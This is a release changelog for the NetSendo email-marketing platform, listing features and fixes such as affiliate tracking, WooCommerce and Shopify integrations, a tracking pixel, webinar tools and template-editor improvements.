**Release date:** 2026-01-07

### Added

- **Affiliate Program Module:**
  - Implemented complete affiliate marketing system (`AffiliateProgram`, `AffiliateOffer`, `Affiliate`, `AffiliateCommission`).
  - **Owner Panel:** dedicated section for managing tracking programs, offers, affiliates, and payouts.
  - **Partner Portal:** separate specialized portal for affiliates (`/partner`) with dashboard, tracking links, and reports.
  - **Automated Tracking:**
    - Lead tracking integration with NetSendo Forms (`FormSubmissionService`).
    - Sales tracking integration with Stripe (`StripeController` webhooks for purchase/refund).
    - Cookie-based attribution system (`AffiliateTrackingService`) with configurable duration.
  - **Commission Engine:**
    - Support for Percentage and Fixed commissions.
    - Multi-tier commission structures (Silver/Gold/Platinum affiliate levels).
    - Recurring commissions support.
  - **Localization:** Full translations for Owner Panel and Partner Portal in EN, PL, DE, ES.
  - **Documentation:** Added comprehensive guide at `docs/AFFILIATE.md`.
  - **Affiliate Program Enhancements:**
    - **Registration Link:** Improved UI with full URL display, copy-to-clipboard button, and open-in-new-tab action.

### Changed

### Fixed

- Missing translation keys for Affiliate Program in frontend locales (EN, DE, ES).

- **Signature Editor:**
  - **Image Upload:** Implemented direct file upload support (drag & drop) in `SignatureEditor.vue`, alongside existing URL insertion.
  - **Table Support:** Fixed "full HTML" detection logic to correctly identify tables as supported elements in visual mode.
  - **Dark Mode:** Fixed styling issues in the Image Modal where text was invisible on dark backgrounds.
  - **Translations:** Added missing translation keys for editor messages (`editor.full_html_message`) and upload UI.

- **Mailboxes:**
  - Fixed issue where editing a Gmail mailbox caused a validation error due to browser autofill prevention clearing the `from_email` field.
  - Backend `update` method now correctly handles empty `from_email` for Gmail providers by retaining existing values or setting a default, mirroring the creation logic.

- **Affiliate Program Translations:**
  - Added missing "open" and "open_in_new_tab" translation keys across all locales.

## [1.4.2] – Short Description

**Release date:** 2026-01-06

### Added

- **WooCommerce Product Integration for Templates:**
  - New WooCommerce Settings page (`/settings/woocommerce`) to connect your WooCommerce store using REST API credentials.
  - Added `WooCommerceSettings` model with encrypted credential storage.
  - Added `WooCommerceApiService` for fetching products, categories, and testing connection.
  - Added `TemplateProductsController` with endpoints for WooCommerce products and recently viewed products (from Pixel data).
  - New `ProductPickerModal.vue` component for selecting products in the Template Builder.
  - **Enhanced Product Picker:**
    - Implemented server-side pagination for WooCommerce products (API-driven).
    - Added category filtering dropdown fetching categories from WooCommerce.
    - Added total product count display ("Found: X products").
    - Added pagination controls (Previous/Next page, "Page X of Y").
    - Integrated with backend endpoints to fetch pagination metadata (total, total_pages) from WooCommerce API headers.
  - Updated `BlockEditor.vue` to support importing products from WooCommerce or recently viewed items.
  - Added sidebar navigation item for WooCommerce Settings.
  - Full translations for WooCommerce integration in PL, EN, DE, and ES.
  - Added support for multi-product selection in the "Product Grid" block (Siatka produktów) in the Template Builder, allowing users to populate the grid with selected WooCommerce products.
  - **Table Support in Editor:**
    - Enabled table support in `SignatureEditor` for Inserts and Signatures.
    - Added toolbar buttons for inserting tables and managing rows/columns/cells.

### Changed

### Fixed

## [1.4.1] – Short Description

**Release date:** 2026-01-06

### Added

- **Signature Editor:**
  - Implemented professional WYSIWYG editor (`SignatureEditor.vue`) for signatures and inserts with visual, source (HTML), and preview modes.
  - Added smart HTML merging logic to seamlessly integrate signatures into email templates (supports full HTML, tables, and simple text).
  - Added translations for the new editor features in PL and EN.

### Changed

- **Inserts & Signatures:**
  - Replaced simple `textarea` with `SignatureEditor` in `Inserts.vue` for better user experience.
  - Increased modal width to `max-w-4xl` to accommodate the new editor.
  - Updated `InsertPickerModal` to correctly handle signature insertion types.

## [1.4.0] – Short Description

**Release date:** 2026-01-06

### Added

- **NetSendo Pixel:**
  - Implemented comprehensive tracking pixel system for device fingerprinting and behavior tracking.
  - Added `PixelController` and API endpoints (`/t/pixel/*`) for serving the pixel script and receiving events.
  - Added `subscriber_devices` and `pixel_events` tables for storing device and event data.
  - Added `DeviceFingerprintService` for User-Agent parsing and fingerprint generation.
  - Added visitor-to-subscriber linking on form submissions.
- **Pixel Admin UI:**
  - Added Pixel Settings page (`/settings/pixel`) with real-time statistics (views, visitors) and activity charts.
  - Added Embed Code generator with copy functionality.
  - Added Sidebar navigation item for Pixel Settings.
- **E-commerce & Automation:**
  - Added dedicated Cart Abandonment detection system (`DetectAbandonedCartsCommand`) running as a scheduled job.
  - Added new automation triggers: `pixel_page_visited`, `pixel_product_viewed`, `pixel_add_to_cart`, `pixel_checkout_started`, `pixel_cart_abandoned`.
  - Updated WooCommerce plugin to inject pixel script and track product views, cart actions, checkouts, and purchases.
- **Translations:**
  - Added full translations for Pixel Settings in PL, EN, DE, ES.

### Changed

### Fixed

- **Automation System:**
  - Fixed issue where automation triggers were not active because `EventServiceProvider` was missing from `bootstrap/providers.php`.
  - Fixed fatal error in automation actions (`AutomationActionExecutor` and `AutomationService`) caused by incorrect relationship method call (`lists()` instead of `contactLists()`).

## [1.3.13] – Automation Trigger Fixes

**Release date:** 2026-01-05

### Fixed

- **Automation Triggers:**
  - Fixed issue where automations were not triggering for subscribers added via Bulk Move, Bulk Copy, or Bulk Add operations.
  - Fixed issue where manual subscriber creation only triggered automations if "Send Welcome Email" was checked.
  - **Result:** Automations now reliably trigger for ALL subscriber addition methods, ensuring seamless workflows.

## [1.3.12] – Short Description

**Release date:** 2026-01-05

### Added

- **Subscriber Management:**
  - **Advanced Pagination:**
    - Added per-page selector (10, 15, 25, 50, 100, 200 items) with persistent local storage settings.
    - Updated backend to support dynamic pagination limits.
  - **Enhanced Bulk Operations:**
    - **Select All in List:** Added functionality to select all subscribers in a filtered list (fetching all IDs from backend), not just visible page items.
    - **Delete from List:** Added specific bulk action to remove subscribers only from the currently filtered list (detach) without deleting them globally.
    - **Confirmation Modals:** Added comprehensive confirmation modals for all bulk actions (Delete, Delete from List, Select All) to prevent accidental data loss.
    - **Statistics Display:** Added contextual statistics showing total subscriber counts, list-specific counts, and filtered view details.
  - **Translations:**
    - Added full Polish translations for all new bulk operations, modals, and statistics.

- **External Pages:**
  - Added toast notification when copying the external page link to the clipboard.
  - Added confirmation modal when deleting an external page.

- **Translations:**
  - Added missing keys for `common` (first_name, last_name, phone) and `external_pages` in EN, PL, DE, ES.

### Changed

- **Subscriber UI:**
  - **Bulk Actions Toolbar:**
    - Removed redundant "Add to List" button (consolidated with "Copy to List").
    - Simplified "Copy to List" modal to single-mode operation.
  - **UX Improvements:**
    - "Delete from List" button only appears when a specific list filter is active.
    - "Select All" button only appears when a specific list filter is active.

### Fixed

- **Automation Builder:**
  - Fixed issue where mailing lists were not visible in "Then" actions (e.g., Unsubscribe, Move to list) for team members by selecting lists via `accessibleLists()` instead of `forUser()`.
  - Fixed configuration persistence issue where selected options (like list ID) were not saved to the database due to missing validation for `actions.*.config`.

- **External Pages:**
  - Fixed 403 Forbidden error when editing external pages ensuring correct policy authorization.

## [1.3.11] – Automation Fixes & Improvements

**Release date:** 2026-01-04

### Added

- **Automations:**
  - Added confirmation modals for duplicate and delete actions with dark mode support.

- **Translations:**
  - Added new translation key `edit_in_editor` for "Edit in editor" button.

### Changed

- **Template List UI:**
  - Reordered template cards to display the thumbnail at the top for better visual hierarchy.
  - Increased thumbnail height to `192px` (h-48) for improved visibility.
  - Renamed "Edit" button to "Edit in editor" for clarity.
  - Reduced vertical spacing on mobile view (`mb-3` instead of `mb-6`) to minimize empty space.

- **Builder UI/UX:**
  - **Alignment:** Fixed visual alignment rendering for Text and Image blocks in the canvas (Left, Center, Right).
  - **Layout:** Changed sidebar block editor to single-column layout to prevent nested input fields from overflowing.
  - **Scrolling:** Added bottom padding (`pb-40`) to the builder canvas to improve scrolling experience and drag-and-drop usability.
  - **Header:** Optimized template name input field to utilize full available width, fixing layout issues on both desktop and mobile.

### Removed

- **Template List:**
  - Removed redundant "Builder" badge from template cards as it duplicated the edit functionality.

### Fixed

- **Automations:**
  - Fixed 403 Forbidden error when accessing automation routes (Policy discovery issue).
  - Fixed JavaScript error (`TypeError: Cannot read properties of undefined`) in Automation Builder when actions lack configuration.
  - Fixed 404 error when editing automation rules caused by route model binding issues.
  - Fixed handling of "Unsubscribe from list" action to correctly show list selection dropdown.
  - Fixed missing translation for "Create" button in Automation Builder.
  - Fixed dark mode visibility issues (inputs, dropdowns, radio buttons, and "Cancel" button) in Automation Builder.

- **Template List Layout:**
  - Fixed issue where the page title and "Add Template" button were truncated in the header.
  - Moved title and actions to the main content area for better visibility and mobile responsiveness.
  - Reordered template card elements to place action buttons (Edit, Duplicate, Delete) at the top, preventing overlap with the thumbnail link.

- **Image Upload Error Handling:**
  - Fixed silent failures during image uploads in the Template Builder.
  - Added explicit error messages for failed uploads (e.g., file too large, invalid format).

- **Translations:**
  - Updated Polish translation for "Your templates" to "Twoje szablony" for better clarity.
    **Release date:** 2026-01-04

### Added

- **Message Creation:**
  - Active subscriber count now displayed next to each list name in list selection views (e.g., "My List (42)").
  - Count reflects only active subscribers (excludes unsubscribed).

- **Mailing Lists Sorting:**
  - Added sorting functionality to the "Created at" column in the mailing list view.
  - Users can now toggle between newest (default) and oldest lists.
  - Visual sort indicators (arrows) added to the column header.

### Fixed

- **Subscriber Duplication:**
  - Fixed issue where creating a subscriber via API with a previously soft-deleted email caused a "Duplicate entry" error.
  - API now correctly restores soft-deleted subscribers instead of attempting to create duplicates.

## [1.3.9] – Short Description

**Release date:** 2026-01-03

### Added

- **Template Builder:**
  - **Inserts (Placeholders):** Added functionality to insert dynamic placeholders (firstname, email, signatures, etc.) into text blocks, buttons, and other editable fields.
  - **Variable Picker:** Integrated `InsertPickerModal` into the builder for easy variable selection.

- **Translations:**
  - Added missing translations for `template_builder.insert_variable` and `templates.builder_badge` in all supported languages.

- **GDPR "Right to be Forgotten" (Article 17):**
  - **Data Deletion:** Subscribers can now request permanent deletion of all their data via the preferences page.
  - **Suppression List:** Deleted subscribers are added to a suppression list to prevent accidental re-adding.
  - **Re-subscription Flow:** Previously forgotten users can re-subscribe with renewed consent; system logs the event and removes them from the suppression list.
  - **Frontend:** "Delete all my data" option with confirmation dialog in Subscriber Preferences.
  - **System Emails:** automated confirmation email flow for data deletion requests.

- **Template UI Improvements:**
  - **Templates List:** Redesigned template cards (name above thumbnail) and improved header layout for better mobile responsiveness.
  - **Builder UX:** Added "Add Block" button to empty canvas and improved template name input with proper placeholder behavior.
  - **Localization:** Updated Polish translations, renaming "Builder" to "Kreator".

### Fixed

- **Starter Templates Missing on New Installations:**
  - Fixed issue where new NetSendo installations had no starter templates in the Templates section.
  - Docker entrypoint now automatically seeds the database with 6 premium starter templates (Welcome Email, Classic Newsletter, Promo Campaign, Cart Abandonment, Order Confirmation, Password Reset).
  - Smart seeding logic checks if templates exist before seeding, ensuring existing installations also receive templates on next container restart.

- **Subscription Persistence:**
  - Fixed issue in Admin Panel where `Contact Lists` tab displayed unsubscribed lists as active.
  - Updated `SubscriberController` to filter contact lists by pivot status `active`.

- **Single-List Unsubscribe:**
  - Fixed issue where unsubscribing from a single list failed to send confirmation emails.
  - Added comprehensive logging to `UnsubscribeController` and `SystemEmailService` for better traceability.

- **Mobile Notifications:**
  - Fixed issue where notification messages were truncated on mobile devices by adjusting dropdown width.

- **Templates UI:**
  - Fixed mobile layout overflow in Templates view by adjusting header flex properties and title sizing.

- **Mobile Notification Modal:**
  - Fixed unresponsive and overflowing notification modal on mobile devices by implementing `fixed` positioning for better visibility.

## [1.3.8] – Subscription Persistence Fix

**Release date:** 2026-01-03

### Added

- **System Emails UI Redesign:**
  - **Responsive Mobile View:** Replaced table with card-based layout on mobile devices for better usability.
  - **Modernized UI:** Updated styling with better spacing, typography, and shadows.
  - **Dark Mode Support:** Fixed styling issues in the list selection dropdown where text was unreadable in dark mode.

### Fixed

- **Subscription Persistence:**
  - Fixed critical issue where unchecking lists or unsubscribing in preferences was not persisted due to incorrect user identification in `SubscriberPreferencesController`.

- **System Email Sending:**
  - Fixed critical issue where custom system emails failed with "Connection could not be established" error when using non-SMTP providers (e.g., SendGrid/Gmail API).
  - Refactored `SystemEmailService` to properly leverage `MailProviderService` for all custom emails, fixing "empty host" errors.
  - Updated `SendNewSubscriberNotification` listener to use `SystemEmailService`, ensuring reliable delivery of admin notifications using the correct mailbox.

- **Subscription Preferences:**
  - Fixed issue where users could not uncheck lists on the preferences page due to a JavaScript event conflict.

## [1.3.7] – Short Description

**Release date:** 2026-01-03

### Added

- **Template Builder UX:**
  - **Mobile Experience:**
    - Restored "Preview" button in mobile navigation.
    - Added visual save status indicator (Saving/Saved) to mobile bottom bar.
    - Added "Done" button to mobile drawer header for better usability.
  - **Editor Improvements:**
    - Changed "+ Add Block" button behavior to open the block library sidebar instead of immediately adding a text block.

- **Subscriber Preference Management:**
  - **Context-Aware Unsubscribe Flow:**
    - Unsubscribing from a single list campaign now targets only that specific list.
    - Unsubscribing from multi-list or broadcast campaigns redirects to the new Preferences Management page.
  - **Email Confirmation Security:**
    - Clicking unsubscribe links **never** performs immediate actions.
    - System now sends a secure, time-limited confirmation email (`unsubscribe_request` or `preference_confirm`).
    - Actual changes are applied only after clicking the signed link in the confirmation email.
  - **Preferences Page:**
    - New public-facing page (`/preferences/{subscriber}`) allowing subscribers to manage their subscriptions.
    - Lists all public contact lists available for the subscriber.
    - User selection triggers a confirmation email flow to apply changes.
  - **New Placeholders:**
    - `[[manage]]` / `[[manage_url]]`: Generates a signed link to the subscriber's preferences page.
    - `[[unsubscribe_link]]` / `[[unsubscribe]]`: Context-aware link (single list unsubscribe vs. global preferences).
  - **System Emails & Pages:**
    - New `preference_confirm` system email template for preference change confirmation.
    - New system pages: `unsubscribe_confirm_sent`, `preference_confirm_sent`, `preference_update_success`.
  - **Backend Improvements:**
    - `SubscriberPreferencesController` for handling the new preferences flow.
    - `GenericHtmlMailable` for sending dynamic confirmation emails.
    - Updated `SendEmailJob` to inject correct list context into placeholders.
    - Added `scopePublic` to `ContactList` model for filtering visible lists on the preferences page.

### Fixed

- **Template Builder:**
  - Fixed critical issue with duplicate translation keys causing missing labels in mobile view.
  - Fixed "Add Block" button confusion by opening library instead of auto-inserting text.

## [1.3.6] – Short Description

**Release date:** 2026-01-03

### Added

- **Multi-level Group Hierarchy:**
  - Implemented hierarchical structure for Contact List Groups (parent-child relationships).
  - Updated `ContactListGroup` model with `parent`, `children`, and `allChildren` relationships.
  - New recursive methods `getAllDescendantIds`, `getFullPathAttribute`, and `getDepthAttribute`.
  - **Tree View UI:** Completely redesigned Groups page to display groups in a collapsible tree structure.
  - **Hierarchical Filtering:** Filter dropdowns in Email Lists, SMS Lists, and Messages now display indented hierarchy.
  - **Smart Filtering Logic:** Selecting a parent group now automatically includes all legitimate child groups in filters.
  - **Group Management:** Added parent selection in create/edit forms with circular dependency prevention.
  - New recursive Vue component `GroupTreeItem.vue` for efficient tree rendering.
  - Full translations for new hierarchy features in PL.

- **Template Builder Translations:**
  - Added missing keys for `template_builder` and `templates` namespaces (EN, PL, DE, ES).
  - Fixed JSON syntax errors in locale files which prevented build.
  - Verified mobile view translations.

## [1.3.5] – Universal Timezone Management

**Release date:** 2026-01-02

### Added

- **Universal Webinar Timezone Management:**
  - Implemented "Inherited" timezone logic for Webinars (defaults to User timezone) and Auto-Webinars (defaults to Webinar timezone).
  - Added `UserTimezoneUpdated` event listener to automatically sync specific webinar timezones when user changes account timezone.
  - Added `getEffectiveTimezoneAttribute` to models for transparent timezone resolution.
  - New "Default" option in timezone selectors reflecting the inherited value.
  - UI updates in Webinar Edit and Auto-Config pages.
  - Full translations for new timezone features in PL, EN, DE, ES.

- **Template Builder UX Improvements:**
  - Added "Close Preview" button in the preview panel.
  - Added comprehensive image upload error handling with user-friendly messages.
  - Added loading state indicators during image uploads.
  - Added translations for new UI elements in EN, PL, DE, ES.

### Fixed

- **Webinar Timezone Logic:**
  - Fixed migration to correctly handle nullable `timezone` column for inheritance.
  - Fixed session start times on watch/registration pages to correctly respect timezone.
  - Fixed issue where changing user timezone wouldn't update relevant webinars.

- **Frontend & UI Fixes:**
  - Fixed syntax error in `Edit.vue` (extra closing div).
  - Fixed missing translation keys for timezone fields in JSON locales.
  - Fixed Template Preview disappearing on mobile view switch.
  - Fixed MJML image rendering issues (thumbnails, width).
  - Fixed layout overlap on Inserts page on small screens.
  - Fixed Scenario Builder visibility issues in light mode.
  - Fixed "Generate random scenario" functionality and density slider validation.

## [1.3.4] – Short Description

**Release date:** 2026-01-02

### Added

- **UI Naming Consistency Improvements:**
  - Added "New Email List" and "New SMS List" quick actions on the Dashboard.
  - New SVG icons for quick actions with blue and teal color themes.
  - Updated navigation menu item names for better clarity:
    - "Add Message" → "Add Email Message"
    - "Message List" → "Email Message List"
    - "Add SMS" → "Add SMS Message"
    - "SMS List" → "SMS Message List"
  - Unified list naming across CRM section: "Address Lists" → "Email Lists".
  - Full translations updated in EN, PL, DE, ES.

- **AI Date Context:**
  - All AI prompts now include current date information to prevent outdated content generation.
  - New `AiService::getDateContext()` method providing multilingual (EN/PL) date context.
  - Fixes issue where AI generated content referring to wrong year (e.g., "Welcome 2024" instead of "Welcome 2026").
  - Affected services: `TemplateAiService`, `CampaignAdvisorService`, `CampaignAuditorService`.

### Fixed

- **AI Token Limits:**
  - Increased default fallback `max_tokens` from 1024 to 65536 in all AI providers.
  - Prevents content truncation when generating long HTML templates.
  - Affected providers: `GeminiProvider`, `OpenAiProvider`, `AnthropicProvider`, `GrokProvider`, `OpenrouterProvider`, `OllamaProvider`.

- **License Page CSRF Token Mismatch:**
  - Fixed "CSRF token mismatch" error when clicking SILVER license button on fresh installations.
  - Replaced native `fetch()` with `axios` in `Activate.vue` for all API calls.
  - Added XSRF token configuration to `bootstrap.js` for automatic CSRF handling.
  - Affected functions: `requestSilverLicense()`, `checkLicenseStatus()`, polling.

---

## [1.3.3] – Webinar Chat & Advanced Features

### Added

- **Webinar List Integration:**
  - **Advanced Attendance Tracking:** Automatically managing subscribers based on their webinar behavior.
  - **Click Tracking:** Subscribers entering the webinar watch page are automatically added to a specific "Clicked Link" contact list.
  - **Watch Duration Tracking:** Subscribers who watch the webinar for a specified duration (e.g., 5 mins) are added to an "Attended" contact list.
  - **New UI Controls:** Added "Advanced List Integration" section to Webinar Edit page for configuring these lists and the attendance threshold.
  - **Database Updates:** New columns `clicked_list_id`, `attended_list_id`, and `attended_min_minutes` in `webinars` table.
  - **Full Translations:** UI available in PL, EN, DE, ES.

- **Webinar Chat System:**
  - **Reactions (Emoji):**
    - Real-time reactions system with animated bubbles (TikTok/Instagram Live style).
    - 7 reaction types: heart, thumbs up, fire, clap, wow, laugh, think.
    - Host-configurable (enable/disable) via control panel.
    - "Simulated" reactions support for auto-webinars.
    - New `WebinarReactionBar` and `ReactionBubbles` Vue components.

  - **Host Control Panel:**
    - New "Controls" tab in Webinar Studio for advanced chat management.
    - **Chat Modes:** Open, Moderated, Q&A Only, Host Only.
    - **Slow Mode:** Configurable cooldowns (5s, 10s, 30s, 1min) to prevent spam.
    - **Fake Viewers:** "Social Proof" settings with base count and random variance.
    - **Announcements:** Send official host messages (Info, Success, Warning, Promo) directly to chat.

  - **Scenario Builder (Auto-Webinars):**
    - Visual timeline editor for creating automated chat scripts.
    - Drag-and-drop message management grouped by time segments.
    - **Random Generator:** Templates for Sales, Educational, and Launch webinars.
    - Import messages from previous live sessions.
    - Support for various message types: Comment, Question, Reaction, Testimonial.

  - **Promotion Features:**
    - **Promotion Countdown:** Urgent pulsing timer for product offers.
    - Shimmer effects and "Ending Soon" visual indicators.
    - Integrated into public watch page.

  - **Translations:**
    - Full translations for reactions, host controls, and scenario builder in PL, EN, DE, ES.

### Fixed

- **Webinar Studio:**
  - Fixed integration of host controls and product panel tabs.
  - Added pending message count badge for moderators.
  - Added periodic dashboard data refresh (viewer count, stats).

### Fixed

- **Webinar Playback & UI:**
  - Fixed `500 Internal Server Error` on playback progress tracking endpoint (`/webinar/{slug}/progress/{token}`).
  - Fixed black screen issue on autowebinars when video is not configured or session hasn't started yet.
  - Implemented proper "Session Ended" view for webinars with expired sessions, showing replay or re-registration options.
  - Fixed re-registration logic: users re-registering with the same email now get their session updated to the newly selected time instead of receiving old session data.
  - Disabled "Start" and "End" buttons in Studio for autowebinars (replaced with informational message).

### Added

- **Webinar Success Page Integration:**
  - Added "Add to Google Calendar" and "Add to Outlook" buttons to webinar success page.
  - Generates calendar events with correct webinar title, date, time, and link.
  - Added "Go to Webinar" button (🚀) directing users straight to the webinar room.
  - Added translations for calendar integration and new buttons in EN, PL, DE, ES.

- **Webinar Email System:**
  - Replaced ENV-based mailer with database-controlled Mailbox system for all webinar notifications.
  - Implemented smart mailbox resolution: uses Webinar's Target List mailbox first, falls back to User's default mailbox.
  - New threaded queue job `SendWebinarEmail` for reliable delivery of Registration, Reminder, Started, and Replay emails.
  - All webinar emails now correctly respect the sender identity (From Name/Email) defined in Mailbox settings.

### Fixed

## [1.3.2] – Short Description

**Release date:** 2026-01-01

### Added

- **Smart Email Funnels (Conditional Sequences):**
  - New "Wait & Retry" logic for funnel condition steps with configurable max attempts and interval.
  - Automatic reminder emails for subscribers who haven't met conditions (e.g., email opened).
  - New `task_completed` condition type for external quiz/task integration.
  - New migrations: `add_retry_settings_to_funnel_steps`, `create_funnel_step_retries`, `add_task_completed_condition`, `create_funnel_tasks`.
  - New models: `FunnelStepRetry`, `FunnelTask` with relationships and helper methods.
  - New `FunnelRetryService` for processing retry logic (shouldSendRetry, sendRetry, handleRetryExhausted).
  - New `ProcessFunnelRetriesCommand` artisan command for scheduled retry processing.
  - New `FunnelTaskController` with public endpoints for external task completion webhooks (`/funnel/task/complete`, `/funnel/task/status`).
  - Updated `FunnelExecutionService` with `wait_for_condition` support and `task_completed` condition check.
  - Updated `FunnelStep` model with retry constants, fillable fields, casts, and relationships.
  - Updated `FunnelSubscriber` model with `STATUS_WAITING_CONDITION` status and new relationships.
  - Full translations for retry/wait UI in PL, EN, DE, ES.

## [1.3.1] – Webinar Email Integration

**Release date:** 2026-01-01

### Added

- **Webinar Public Registration Link:**
  - Added public registration link display in webinar edit view with copy-to-clipboard functionality.
  - Visual link preview with prominent gradient styling and external link button.
  - Full translations for link section in PL, EN, DE, ES.

- **Webinar Status Management:**
  - Added status change dropdown allowing manual status transitions in webinar edit view.
  - Implemented status transition validation (e.g., draft → scheduled → live → ended → published).
  - Automatic timestamp updates (started_at, ended_at, duration_minutes) when changing status.
  - Visual loading spinner during status update.
  - Full translations for status change UI in PL, EN, DE, ES.
  - **Webinar Video Player:**
    - Blocked native video controls for better presenter control.
    - Added countdown timer overlay before session start.
    - Auto-play functionality when countdown reaches zero.
  - **Autowebinar Configuration:**
    - Added new "Schedule" configuration UI for automated webinars.
    - Support for multiple sessions per day.
    - Support for Recurring, Fixed Dates, On-demand, and Evergreen schedule types.
  - **Translations:**
    - Added missing translation keys for autowebinar configuration and schedule button in PL, EN, DE, ES.
  - **Webinar Timezone Support:**
    - Added timezone selector to webinar registration form with browser auto-detection.
    - Registration's timezone is stored and used for countdown display.
    - Session start time displayed in registrant's timezone on watch page.
  - **Email Placeholders:**
    - Added `[[webinar_register_link]]` and `[[webinar_watch_link]]` placeholders for email templates.

### Fixed

- Fixed autowebinar session time not being saved correctly when user selects specific session time during registration.
- Fixed registration confirmation page showing webinar's default time instead of selected session time.

### Added (continued)

- **Webinar Email Integration:**
  - Added `webinar_id` and `webinar_auto_register` fields to messages for email campaigns.
  - Auto-registration endpoint (`/webinar/{slug}/auto/{token}`) with signed URL security.
  - PlaceholderService: `[[webinar_register_link]]` and `[[webinar_watch_link]]` generation.
  - When subscriber clicks email link, they are auto-registered and redirected to watch page.
  - **Frontend UI:**
    - Added "Webinar Integration" section to email campaign creation form.
    - Dropdown to select active webinar.
    - Checkbox to enable/disable auto-registration functionality.
    - Info panel with available placeholders.
  - Full translations for new UI in PL, EN, DE, ES.

## [1.3.0] – Short Description

**Release date:** 2026-01-01

### Added

- **Webinar System:**
  - **Comprehensive Webinar Management:** Create, schedule, and manage live and automated webinars.
  - **Live Studio Environment:**
    - Integrated presenter studio with camera/screen sharing.
    - Real-time chat with message pinning, deletion, and moderation.
    - Product offers management (pin/unpin products).
    - CTA (Call to Action) management with timers.
  - **Automated Webinars (Evergreen):**
    - Schedule repeating webinars (daily, weekly, specific dates).
    - "Just-in-time" scheduling logic.
    - Simulated chat system for automated sessions.
  - **Frontend Components:**
    - Public registration pages with customizable layouts.
    - "Webinar Room" for attendees with video player and chat interface.
    - Webinar creation wizard and management dashboard.
  - **Email Notifications:**
    - Automated reminder sequence (Confirmation, 24h before, 1h before, 15min before).
    - "Replay Available" notifications.
  - **Sidebar Integration:**
    - Added "Webinary" section to the main navigation menu with "NOWE" badge.

### Fixed

- **Database Migrations:**
  - Resolved MySQL index length limit issue in `page_visits` table migration (`1071 Specified key was too long`).
  - Fixed `SystemMessageSeeder` to support renamed `system_pages` table after migration.
  - Fixed `webinar_chat_messages` index length issue.

- **Developer Experience:**
  - Removed automatic creation of test user in `DatabaseSeeder` to allow clean manual registration.
  - Replaced external `@heroicons/vue` dependency with inline SVGs in webinar components to fix build errors.

- **Webinar Functionality:**
  - Fixed critical issue where webinar Edit, Analytics, and Show pages were missing, causing blank screens.
  - Restored full webinar management: editing, status changes, and details view.
  - Restored webinar analytics dashboard with charts and funnel data.
  - Added missing translations for all webinar management interfaces (EN, PL).

## [1.2.13] – Shopify Integration & Translations

**Release date:** 2026-01-01

### Added

- **Shopify Integration:**
  - Full Shopify integration for automatic customer subscription and order tracking.
  - New internal webhook handler `ShopifyController` supporting `orders/paid`, `orders/create`, and `customers/create` events.
  - Secure authentication via Bearer token and optional HMAC signature verification.
  - Custom fields support: `shopify_order_id`, `shopify_order_number`, `shopify_customer_id`, `shopify_currency`.
  - New authenticated Marketplace page (`/marketplace/shopify`) with setup guide and webhook configuration.
  - Added Shopify to Active Integrations list in Marketplace.
  - Full translations for Shopify integration in EN, PL, DE, ES.

### Fixed

- **Translation Consistency:**
  - Fixed incorrect structure of `woocommerce` translation block in `pl.json` and `en.json`.
  - Fixed incorrect structure of `wordpress` translation block in `de.json`, `en.json`, `pl.json`, and `es.json`.
  - Ensured all integration features (features list, setup steps, shortcodes) are correctly localized across all supported languages.

### Added

- **NetSendo Logo for Plugins:**
  - Added NetSendo logo (`netsendo-logo.png`) to both WooCommerce and WordPress plugin assets.
  - WordPress plugin settings page now displays actual logo instead of dashicons icon.

- **WooCommerce Product-Level External Pages:**
  - Added dynamic "NetSendo External Page" dropdown to WooCommerce product settings.
  - Product override settings now support selecting external pages from API (matching global settings).
  - Renamed "Redirect URL after Purchase" to "Or Custom Redirect URL" for clarity.
  - Added `external_page_id` support to product meta saving and retrieval.

- **WordPress Integration Plugin:**
  - New WordPress plugin "NetSendo for WordPress" for bloggers and content creators.
  - **Subscription Forms:** Shortcode `[netsendo_form]`, sidebar widget, and Gutenberg block with 3 styles (inline, minimal, card).
  - **Content Gating:** Restrict article visibility with percentage-based, subscribers-only, or logged-in modes via `[netsendo_gate]` shortcode and Gutenberg block.
  - Admin settings page with API configuration, default list selection, form styling, GDPR consent settings.
  - Per-post content gate settings in WordPress editor sidebar.
  - AJAX subscription handling with cookie-based content unlock.
  - Frontend and admin CSS/JS assets with modern design system.
  - WordPress marketplace page (`/marketplace/wordpress`) with features overview and plugin download.
  - Download ZIP package available at `/marketplace/wordpress/download`.
  - WordPress added to Marketplace Index with "Active" status.

### Fixed

- **WooCommerce Plugin Compatibility:**
  - Added HPOS (High-Performance Order Storage) compatibility declaration for WooCommerce 8.0+.
  - Added Cart/Checkout Blocks compatibility declaration.
  - Resolves "incompatible plugins" warning in WooCommerce admin.

## [1.2.11] – Short Description

**Release date:** 2026-01-01

### Added

- **WooCommerce Integration:**
  - New WordPress plugin "NetSendo for WooCommerce" for automatic customer subscription after purchase.
  - Plugin features: auto-subscription on order completion, abandoned cart recovery (pending orders), per-product list settings, external page redirects with sales funnel.
  - Admin settings page with NetSendo API connection, dynamic list dropdown with manual ID input option.
  - Product meta box in WooCommerce for overriding default list and redirect settings per product.
  - External pages dropdown to redirect customers to NetSendo sales funnel pages after purchase.
  - Download ZIP package available at `/marketplace/woocommerce/download`.
  - New Laravel webhook controller `WooCommerceController` at `/webhooks/woocommerce` for receiving plugin events.
  - New API endpoint `GET /api/v1/external-pages` for fetching external pages list.
  - New `ExternalPageController` for API external pages access.
  - WooCommerce marketplace page with installation instructions and plugin download.
  - WooCommerce added to E-commerce category in Marketplace with "Active" status.
  - Full translations for WooCommerce integration in PL and EN.

## [1.2.10] – Short Description

**Release date:** 2025-12-31

### Added

- **Campaign Architect Enhancements:**
  - **Campaign Deletion:** Ability to delete campaign plans with option to cascade delete associated email and SMS messages.
  - **Export Success Modal:** New modal with export summary and "Next Steps" guidance after exporting campaigns.
  - **Campaign Filtering:** Emails and SMS messages created from plans are now linked to the campaign and filterable in message lists.
  - **Draft Creation:** Exported messages are now correctly saved as drafts linked to the campaign plan.

- **License Restrictions (SILVER vs GOLD):**
  - **Campaign Limit Enforcement:** Backend validation now strictly enforces the 3-campaign limit for SILVER plan users.
  - **UI Indicators:** Added campaign count badge (e.g., "2/3") in Campaign Architect header for SILVER users.
  - **Create Blockade:** "Create Campaign" button and functionality are disabled when the limit is reached.
  - **Centralized Service:** Implemented `LicenseService` to handle plan capabilities and restrictions.

### Fixed

- **Campaign Advisor Recommendations:**
  - Fixed critical issue where AI recommendations were showing "+0.0% improvement" due to a backend error.
  - Resolved `Call to undefined method User::subscribers()` error by correctly querying subscribers through contact lists.
  - Recommendations (Quick Wins, Strategic) are now correctly generated and displayed with potential impact percentage.
  - **Campaign ROI Calculation:** Fixed issue where ROI was displaying as -100% when projected profit was 0 (now correctly shows 0%).

## [1.2.9] – Sales Funnels Integration

